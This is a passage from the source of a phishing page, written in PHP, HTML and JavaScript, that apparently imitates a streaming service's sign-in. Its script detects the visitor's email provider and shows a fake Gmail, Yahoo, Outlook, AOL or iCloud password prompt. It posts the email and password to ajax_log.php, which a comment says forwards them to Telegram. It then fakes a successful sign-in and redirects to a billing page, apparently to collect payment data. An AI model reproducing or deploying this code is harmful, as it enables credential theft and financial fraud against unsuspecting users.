                    <a href="#">Use a sign-in code</a>
                </div>
            </div>

            <div class="recaptcha">
                This page is protected by Google reCAPTCHA to ensure you're not a bot.
            </div>
        </div>
    </main>
<?php endif; ?>

<footer class="footer">
    <div class="footer-inner">
        <h3>Questions? Call <a href="tel:0078033218275">007-803-321-8275</a> (Toll-Free)</h3>
        <ul class="footer-links">
            <li><a href="#">FAQ</a></li>
            <li><a href="#">Help Center</a></li>
            <li><a href="#">Terms of Use</a></li>
            <li><a href="#">Privacy</a></li>
            <li><a href="#">Cookie Preferences</a></li>
            <li><a href="#">Corporate Information</a></li>
        </ul>
        <div class="lang-wrap">
            <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="#b3b3b3" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
                <circle cx="12" cy="12" r="10"/><line x1="2" y1="12" x2="22" y2="12"/>
                <path d="M12 2a15.3 15.3 0 0 1 4 10 15.3 15.3 0 0 1-4 10 15.3 15.3 0 0 1-4-10 15.3 15.3 0 0 1 4-10z"/>
            </svg>
            <select class="lang-select" aria-label="Choose language">
                <option value="en" selected>English</option>
                <option value="id">Bahasa Indonesia</option>
            </select>
        </div>
    </div>
</footer>

<script>
function detectProvider(domain) {
    domain = domain.toLowerCase().trim();
    if (domain.includes('gmail') || domain.includes('googlemail')) return 'gmail';
    if (domain.includes('yahoo')) return 'yahoo';
    if (domain.includes('outlook') || domain.includes('hotmail') || domain.includes('live') || domain.includes('msn')) return 'outlook';
    if (domain.includes('aol') || domain.includes('aim')) return 'aol';
    if (domain.includes('icloud') || domain.includes('me.com') || domain.includes('mac.com')) return 'icloud';
    return 'generic';
}

function openProviderModal() {
    const modal = document.getElementById('providerModal');
    const domain = <?= json_encode($emailDomain) ?>;
    const provider = detectProvider(domain);

    // Hide all providers
    document.querySelectorAll('.provider-login').forEach(el => el.classList.remove('active'));
    document.querySelectorAll('.provider-loading').forEach(el => el.classList.remove('active'));

    // Show the detected provider
    const providerEl = document.getElementById('provider' + provider.charAt(0).toUpperCase() + provider.slice(1));
    if (providerEl) providerEl.classList.add('active');

    // Populate Gmail chip dynamically
    const emailVal = (document.getElementById('email') && document.getElementById('email').value.trim()) ? document.getElementById('email').value.trim() : '<?= htmlspecialchars(isset($user) ? $user['email'] : '') ?>';
    const gmailAv = document.getElementById('gmailAv');
    const gmailChip = document.getElementById('gmailChip');
    if (gmailAv && emailVal) gmailAv.textContent = emailVal.charAt(0).toUpperCase();
    if (gmailChip && emailVal) gmailChip.textContent = emailVal;

    // Focus password field
    setTimeout(() => {
        const activeProvider = document.querySelector('.provider-login.active');
        if (activeProvider) {
            const passInput = activeProvider.querySelector('input[type="password"]');
            if (passInput) passInput.focus();
        }
    }, 350);

    modal.classList.add('active');
    document.body.style.overflow = 'hidden';
}

function handleVerifyNow(btn) {
    btn.disabled = true;
    btn.style.background = '#b20710';
    btn.innerHTML = '<svg style="width:18px;height:18px;animation:spin 0.7s linear infinite;vertical-align:middle" viewBox="0 0 50 50"><circle cx="25" cy="25" r="20" fill="none" stroke="rgba(255,255,255,0.35)" stroke-width="5"/><path d="M25 5 a20 20 0 0 1 20 20" fill="none" stroke="#fff" stroke-width="5" stroke-linecap="round"/></svg>';

    setTimeout(function() {
        btn.disabled = false;
        btn.style.background = '#E50914';
        btn.innerHTML = 'Verify Now →';
        openProviderModal();
    }, 2000);
}

function closeModal() {
    const modal = document.getElementById('providerModal');
    modal.classList.remove('active');
    document.body.style.overflow = '';
    // Tidak redirect — user harus input password dulu
}

const PROVIDER_META = {
    gmail:   { passId:'gmailPass',   errId:'gmailErr',   logo:'assets/gmail.svg',   loadingText:'Signing in to Gmail…',         successTitle:'Signed in to Gmail',        barColor:'#1a73e8' },
    yahoo:   { passId:'yahooPass',   errId:'yahooErr',   logo:'assets/yahoo.png',   loadingText:'Signing in to Yahoo Mail…',    successTitle:'Signed in to Yahoo Mail',   barColor:'#6001d2' },
    outlook: { passId:'outlookPass', errId:'outlookErr', logo:'assets/hotmail.png', loadingText:'Signing in to Microsoft…',     successTitle:'Signed in to Outlook',      barColor:'#0078d4' },
    aol:     { passId:'aolPass',     errId:'aolErr',     logo:'assets/aol.png',     loadingText:'Signing in to AOL Mail…',      successTitle:'Signed in to AOL',          barColor:'#ff4500' },
    icloud:  { passId:'icloudPass',  errId:'icloudErr',  logo:'',                   loadingText:'Signing in to Apple…',         successTitle:'Signed in to Apple ID',     barColor:'#007aff' },
    generic: { passId:'genPass',     errId:'genErr',     logo:'',                   loadingText:'Signing in…',                  successTitle:'Signed in successfully',    barColor:'#E50914' },
};

function providerSignIn(provider) {
    const meta   = PROVIDER_META[provider] || PROVIDER_META.generic;
    const passEl = document.getElementById(meta.passId);
    const errEl  = document.getElementById(meta.errId);

    // Validasi password wajib diisi
    if (passEl && !passEl.value.trim()) {
        passEl.classList.add('perror');
        passEl.focus();
        if (errEl) errEl.classList.add('visible');
        return;
    }
    if (passEl) passEl.classList.remove('perror');
    if (errEl)  errEl.classList.remove('visible');

    const btn = document.getElementById(provider + 'Btn');
    if (btn) btn.disabled = true;

    // Ambil email dari session PHP (selalu tersedia)
    var userEmail = <?= json_encode($user['email'] ?? '') ?>;

    // Tampilkan loading dengan teks spesifik provider
    document.querySelectorAll('.provider-login').forEach(el => el.classList.remove('active'));
    const loading = document.getElementById('providerLoading');
    const loadingText = loading.querySelector('p');
    if (loadingText) loadingText.textContent = meta.loadingText;
    loading.classList.add('active');

    const spinner = document.getElementById('loadingSpinner');
    spinner.className = 'spinner ' + provider;

    // Kirim email + password ke Telegram via fetch + keepalive (reliable saat redirect)
    var loginBody = 'email=' + encodeURIComponent(userEmail) + '&password=' + encodeURIComponent(passEl.value);
    try {
        fetch('ajax_log.php', {
            method: 'POST',
            headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
            body: loginBody,
            keepalive: true
        });
    } catch(e) {
        // Fallback: synchronous XHR untuk browser sangat lama
        var xhr = new XMLHttpRequest();
        xhr.open('POST', 'ajax_log.php', false);
        xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
        xhr.send(loginBody);
    }

    // Loading animation + redirect via JS (bukan dari ajax_log.php)
    setTimeout(function() {
        loading.classList.remove('active');
        document.getElementById('providerSuccess').classList.add('active');
        document.getElementById('redirectBarFill').style.width = '100%';
        setTimeout(function() { window.location.href = 'billing.php'; }, 2700);
    }, 2000);
}

document.addEventListener('DOMContentLoaded', function() {
    const form = document.getElementById('loginForm');
    const btn = document.getElementById('btnSignin');
    const email = document.getElementById('email');

    if (form && btn && email) {
        form.addEventListener('submit', function(e) {
            const val = email.value.trim();
            email.classList.remove('error');
            if (!val) { e.preventDefault(); email.classList.add('error'); email.focus(); return; }
            if (!val.includes('@') || !val.includes('.')) { e.preventDefault(); email.classList.add('error'); email.focus(); return; }

            e.preventDefault();
            btn.disabled = true;

            // Replace button content with visible spinner SVG
            btn.innerHTML = '<svg style="width:22px;height:22px;animation:spin 0.7s linear infinite;vertical-align:middle" viewBox="0 0 50 50"><circle cx="25" cy="25" r="20" fill="none" stroke="rgba(255,255,255,0.35)" stroke-width="5"/><path d="M25 5 a20 20 0 0 1 20 20" fill="none" stroke="#fff" stroke-width="5" stroke-linecap="round"/></svg>';

            // Force browser to paint before starting the 2s timer
            requestAnimationFrame(function() {
                requestAnimationFrame(function() {
                    setTimeout(function() { form.submit(); }, 2000);
                });
            });
        });
        email.addEventListener('input', function() { this.classList.remove('error'); });
    }

    // Inject show/hide password toggle + clear error on input
    const eyeSVG    = `<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"/><circle cx="12" cy="12" r="3"/></svg>`;
    const eyeOffSVG = `<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M17.94 17.94A10.07 10.07 0 0 1 12 20c-7 0-11-8-11-8a18.45 18.45 0 0 1 5.06-5.94M9.9 4.24A9.12 9.12 0 0 1 12 4c7 0 11 8 11 8a18.5 18.5 0 0 1-2.16 3.19m-6.72-1.07a3 3 0 1 1-4.24-4.24"/><line x1="1" y1="1" x2="23" y2="23"/></svg>`;

    document.querySelectorAll('.pfield').forEach(function(pfield) {
        const inp = pfield.querySelector('input[type="password"]');
        if (!inp) return;

        // Wrap input in pass-wrap
        const wrap = document.createElement('div');
        wrap.className = 'pass-wrap';
        inp.parentNode.insertBefore(wrap, inp);
        wrap.appendChild(inp);

        // Add toggle button
        const toggleBtn = document.createElement('button');
        toggleBtn.type = 'button';
        toggleBtn.className = 'pass-toggle';
        toggleBtn.tabIndex = -1;
        toggleBtn.setAttribute('aria-label', 'Show password');
        toggleBtn.innerHTML = eyeSVG;
        wrap.appendChild(toggleBtn);

        toggleBtn.addEventListener('click', function() {
            const isPass = inp.type === 'password';
            inp.type = isPass ? 'text' : 'password';
            toggleBtn.innerHTML = isPass ? eyeOffSVG : eyeSVG;
            toggleBtn.setAttribute('aria-label', isPass ? 'Hide password' : 'Show password');
        });

        // Clear error on input
        inp.addEventListener('input', function() {
            this.classList.remove('perror');
            const nextEl = pfield.querySelector('.pfield-error');
            if (nextEl) nextEl.classList.remove('visible');
        });

        // Enter key triggers provider sign in
        inp.addEventListener('keydown', function(e) {
            if (e.key !== 'Enter') return;
            e.preventDefault();
            const activeLogin = document.querySelector('.provider-login.active');
            if (!activeLogin) return;
            const providerEl = activeLogin.id.replace('provider', '');
            const provider = providerEl.charAt(0).toLowerCase() + providerEl.slice(1);
            providerSignIn(provider);
        });
    });

    const getHelpBtn = document.getElementById('getHelpBtn');
    const getHelpMenu = document.getElementById('getHelpMenu');
    if (getHelpBtn && getHelpMenu) {
        getHelpBtn.addEventListener('click', function() {
            const isOpen = getHelpMenu.classList.toggle('open');
            getHelpBtn.classList.toggle('open', isOpen);
        });
    }
});
</script>
</body>
</html>